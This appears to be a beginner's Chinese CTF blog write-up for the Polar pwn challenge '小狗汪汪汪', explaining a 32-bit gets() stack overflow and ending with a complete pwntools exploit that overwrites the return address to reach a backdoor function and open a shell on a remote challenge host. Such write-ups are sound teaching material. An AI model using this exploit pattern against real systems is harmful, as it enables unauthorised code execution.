---
title: CTF｜Polar-PWN-小狗汪汪汪
date: 2026-05-01 12:00:00
updated: 2026-05-01 12:00:00
categories:
  - CTF解题
tags:
  - CTF
  - 信息安全
  - Pwn
description: 一道面向入门的 32 位栈溢出题：利用 gets 未限制输入长度覆盖返回地址，跳转到后门函数获取 shell。
---

# 前言

这是我第一次写博客。刚学完 pwn，就拿 Polar 平台 PWN 方向的「小狗汪汪汪」作为开山之作。

# 题目信息

- 赛事：【2023 秋季个人挑战赛】
- 类型：Pwn
- 难度：入门
- 考点：栈溢出

# 题目描述

小狗汪汪汪

# 解题环境准备

## 1. 工具清单

- 调试工具：pwndbg / gef
- 反编译工具：IDA Pro 7.7
- 辅助工具：checksec、pwntools（Python 库）

## 2. 题目初步分析（checksec）

```bash
# woof 为题目可执行文件名
checksec woof
```

![checksec 检查结果](/images/pwn1.png)

从输出可以判断：

- 32 位程序
- 未开启 Canary
- 未开启 PIE
- 开启了 NX，需要进一步确认是否存在现成的后门函数

# 详细解题过程

## 1. 反编译分析（IDA / Ghidra）

### 1.1 主函数逻辑

![main() 反编译结果](/images/pwn2.png)

### 1.2 进入 dog() 函数

`init` 是初始化函数，可以跳过。

![dog() 反编译结果](/images/pwn3.png)

可以看到程序使用 `gets(s)` 读取输入，没有限制长度，是典型的栈溢出点。

再看 dog() 的栈结构：

![dog() 栈结构](/images/pwn4.png)

- 溢出偏移量为 `0x9 + 4`：其中 `0x9` 用于填满 9 字节的缓冲区，`4` 字节覆盖保存的 ebp，之后才是返回地址。

### 1.3 查找后门函数

确实存在后门函数：

![后门函数](/images/pwn5.png)

函数地址为 `0x804859B`。

## 2. 漏洞分析

- 漏洞点：`gets(s)` 未限制输入长度，而 `s` 缓冲区只有 9 字节；输入超过 13 字节就会覆盖栈上的返回地址，从而控制程序执行流程。
- 利用思路：程序开启了 NX，无法直接执行栈上的 shellcode；但存在后门函数，可以构造溢出 payload 覆盖返回地址，跳转到后门函数获取 shell。

## 3. 完整 EXP 脚本（pwntools）

```python
from pwn import *

# 连接靶场，替换为实际 IP 与端口
p = remote('1.95.36.136', 2065)

# -------------------- 关键信息 --------------------
# 溢出偏移：9 字节缓冲区 + 4 字节保存的 ebp
offset = 0x9 + 4

# 后门函数地址
backdoor = 0x804859B

# -------------------- 构造 payload --------------------
# 填充垃圾数据 + 用后门地址覆盖返回地址
payload = b'A' * offset + p32(backdoor)

# 发送攻击
p.sendline(payload)

# 获取交互式 shell
p.interactive()
```

![EXP 脚本](/images/pwn6.png)

## 4. 运行 EXP 并获取 Flag

![getshell 结果](/images/pwn7.png)

# 总结复盘

这是一道非常常规的 pwn 栈溢出题，主要考察：

- 使用 checksec 判断程序保护机制
- 计算栈溢出偏移
- 查找后门函数并构造 payload

适合作为栈溢出的入门练习。
